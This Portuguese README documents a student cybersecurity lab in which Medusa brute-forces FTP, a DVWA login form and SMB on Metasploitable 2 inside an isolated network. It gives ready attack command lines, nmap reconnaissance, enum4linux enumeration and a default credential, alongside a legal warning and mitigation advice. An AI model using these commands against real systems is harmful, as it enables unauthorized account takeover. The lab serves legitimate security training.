# 🔐 Ataques de Força Bruta com Medusa — Laboratório de Cibersegurança

> Projeto prático do desafio de conclusão de curso de **Cibersegurança** (DIO).
> Implementação, documentação e compartilhamento de um laboratório de **força bruta**
> usando **Kali Linux** e a ferramenta **Medusa** contra ambientes vulneráveis
> (**Metasploitable 2** e **DVWA**), com foco em entendimento do ataque **e** nas
> medidas de **prevenção**.

---

## ⚠️ Aviso Legal e Ético

Todo o conteúdo deste repositório tem finalidade **exclusivamente educacional** e foi
executado em um **laboratório isolado**, com máquinas virtuais em **rede host-only
(sem acesso à internet)** e de propriedade do autor.

> **Nunca** utilize estas técnicas contra sistemas sem **autorização explícita e por escrito**.
> Acesso não autorizado a sistemas é crime (no Brasil, Lei nº 12.737/2012 — "Lei Carolina Dieckmann",
> e Art. 154-A do Código Penal). O objetivo aqui é formar profissionais capazes de **defender** sistemas.

---

## 🎯 Objetivos de Aprendizagem

- Compreender ataques de força bruta em diferentes serviços (**FTP**, **Web**, **SMB**);
- Utilizar o **Kali Linux** e o **Medusa** para auditoria de segurança em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor **medidas de mitigação**;
- Usar o **GitHub** como portfólio técnico.

---

## 🧰 Ferramentas Utilizadas

| Ferramenta | Função |
|-----------|--------|
| **Kali Linux** | Sistema atacante (contém as ferramentas de pentest) |
| **Metasploitable 2** | Máquina-alvo propositalmente vulnerável |
| **DVWA** | Aplicação web vulnerável (Damn Vulnerable Web Application) |
| **Medusa** | Força bruta paralela em múltiplos protocolos |
| **Nmap** | Reconhecimento e descoberta de serviços |
| **enum4linux** | Enumeração de usuários/compartilhamentos SMB |
| **VirtualBox** | Virtualização e rede host-only |

---

## 🗂️ Estrutura do Repositório

```
desafio-medusa-bruteforce/
├── README.md                     # Este arquivo
├── LICENSE
├── .gitignore
├── wordlists/
│   ├── usuarios.txt              # Lista de usuários para teste
│   ├── senhas.txt                # Lista de senhas para força bruta
│   └── senhas-spraying.txt       # Poucas senhas para password spraying
├── scripts/
│   ├── 01-ftp-bruteforce.sh      # Cenário 1 — FTP
│   ├── 02-dvwa-web-bruteforce.sh # Cenário 2 — Formulário web (DVWA)
│   └── 03-smb-password-spraying.sh # Cenário 3 — SMB + enumeração
├── docs/
│   ├── 01-configuracao-ambiente.md
│   ├── 02-mitigacoes.md
│   └── 03-comandos-uteis.md
└── images/                       # Capturas de tela (evidências)
```

---

## 🖥️ Configuração do Ambiente

Resumo da topologia (detalhes em [docs/01-configuracao-ambiente.md](docs/01-configuracao-ambiente.md)):

```
   ┌──────────────┐     Rede Host-Only      ┌───────────────────┐
   │  Kali Linux  │ ─── ataques (Medusa) ──▶ │  Metasploitable 2 │
   │192.168.56.101│                          │  192.168.56.102   │
   └──────────────┘                          └───────────────────┘
```

Reconhecimento inicial:

```bash
nmap -sn 192.168.56.0/24      # descobre o IP do alvo
nmap -sV 192.168.56.102       # lista serviços e versões
```

> Ajuste os IPs conforme a sua rede. Confira com `ip a` (Kali) e `ifconfig` (Metasploitable).

---

## 🧪 Cenário 1 — Força Bruta em FTP

O serviço **vsftpd** (porta 21) do Metasploitable 2 aceita autenticação em texto claro,
o que o torna um alvo ideal para demonstração.

```bash
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp -t 4 -f -v 4
```

**O que observar:** a linha `ACCOUNT FOUND` indica a credencial válida descoberta
(ex.: `msfadmin:msfadmin`). Em seguida, valide o acesso:

```bash
ftp 192.168.56.102
# usuário e senha descobertos
```

Script pronto: [scripts/01-ftp-bruteforce.sh](scripts/01-ftp-bruteforce.sh)

<!-- ![Medusa encontrou a credencial FTP](images/03-ftp-account-found.png) -->

---

## 🌐 Cenário 2 — Força Bruta em Formulário Web (DVWA)

Ataque automatizado ao formulário de login do DVWA
(`/dvwa/vulnerabilities/brute/`) com o nível de segurança em **low**.

Como formulários HTTP exigem o **cookie de sessão** (`PHPSESSID`), faça login
manual no DVWA, capture o cookie (DevTools → `F12`) e informe no script:

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt \
  -M http -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:"username=%u&password=%p&Login=Login" \
  -m FORM-DATA:"GET" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m HEADER:"Cookie: security=low; PHPSESSID=SEU_COOKIE_AQUI" \
  -t 2 -f -v 4
```

O script também traz uma **alternativa com Hydra** (`http-get-form`), que muitos
consideram mais direta para formulários.

Script pronto: [scripts/02-dvwa-web-bruteforce.sh](scripts/02-dvwa-web-bruteforce.sh)

<!-- ![Força bruta no DVWA](images/06-dvwa-bruteforce.png) -->

---

## 🪟 Cenário 3 — Password Spraying em SMB + Enumeração

**Password spraying** testa **poucas senhas** contra **muitos usuários** — ao
contrário da força bruta tradicional — para **evitar o bloqueio de contas**.

**Etapa 1 — Enumerar usuários:**

```bash
enum4linux -U 192.168.56.102
```

**Etapa 2 — Spraying com Medusa (módulo `smbnt`):**

```bash
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas-spraying.txt \
       -M smbnt -t 1 -v 4
```

Script pronto: [scripts/03-smb-password-spraying.sh](scripts/03-smb-password-spraying.sh)

<!-- ![Password spraying SMB](images/08-smb-spraying.png) -->

---

## 🛡️ Medidas de Mitigação

Resumo (completo em [docs/02-mitigacoes.md](docs/02-mitigacoes.md)):

- **Senhas fortes** (12+ caracteres, complexidade) → amplia o espaço de busca;
- **Bloqueio de conta / rate limiting** → derrota tentativas repetidas;
- **MFA** → a senha sozinha deixa de ser suficiente;
- **Fail2ban** → bane IPs com excesso de falhas;
- **Desabilitar serviços legados** (FTP anônimo, SMBv1);
- **Monitoramento (SIEM/IDS)** → detecta rajadas de logins falhos;
- **Mensagens de erro genéricas** → não revelam se o usuário existe.

---

## 📚 Reflexões e Aprendizados

- Força bruta é eficaz **apenas** quando há senhas fracas e ausência de limites —
  a defesa está no **processo**, não só na ferramenta.
- O **password spraying** mostra por que o bloqueio de conta, sozinho, não basta:
  um atacante pode distribuir as tentativas para passar despercebido.
- A diferença entre os níveis **low / medium / high / impossible** do DVWA é uma
  aula prática de como o **código defensivo** muda o jogo.
- Documentar e **validar** cada acesso obtido é o que separa um teste de um palpite.

---

## 🔗 Referências

- [Documentação do Medusa (JoMo-Kun / foofus)](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Kali Linux Tools — Medusa](https://www.kali.org/tools/medusa/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [OWASP — Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)

---

## 👤 Autor

Projeto desenvolvido como desafio prático do curso de Cibersegurança da **DIO**.

*Feito para aprender a atacar — para aprender a defender.* 🛡️
